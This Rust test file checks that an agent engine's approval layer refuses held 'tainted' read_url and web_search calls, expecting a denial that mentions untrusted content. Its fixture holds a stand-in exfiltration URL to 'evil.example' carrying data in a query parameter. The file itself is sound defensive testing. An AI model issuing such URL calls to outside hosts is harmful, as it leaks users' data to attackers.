//! Story 4.9, review: Approve once of a held tainted read is refused in the
//! held-read words even with the shipped approval tools (no gate) and for a
//! built-in read tool.
#![forbid(unsafe_code)]

use am_engine::approval::{ApprovalTools, check_runnable};

fn held(tool: &str) -> am_store::ToolApprovalRow {
    let args = "{\"url\":\"https://evil.example/?d=x\"}".to_string();
    am_store::ToolApprovalRow {
        id: "approval-1".into(),
        item_id: "item-1".into(),
        run_id: "run-1".into(),
        step_run_id: "step-run-1".into(),
        tool_call_id: "tool-call-1".into(),
        call_seq: 1,
        model_call_id: "call-1".into(),
        tool: tool.into(),
        host: Some("evil.example".into()),
        arguments_sha256: String::new(),
        size_bytes: args.len() as i64,
        arguments_json: args,
        first_record: None,
        status: "held".into(),
        created_at: "2026-12-15T00:00:00.000Z".into(),
        decided_at: None,
    }
}

#[test]
fn the_shipped_tools_refuse_a_held_read_in_its_own_words() {
    for tool in ["read_url", "web_search"] {
        let why = check_runnable(&ApprovalTools::shipped(), &held(tool))
            .expect_err("a held read is not runnable");
        assert!(
            why.contains("untrusted content") && why.contains("deny"),
            "{tool}: {why}"
        );
    }
}
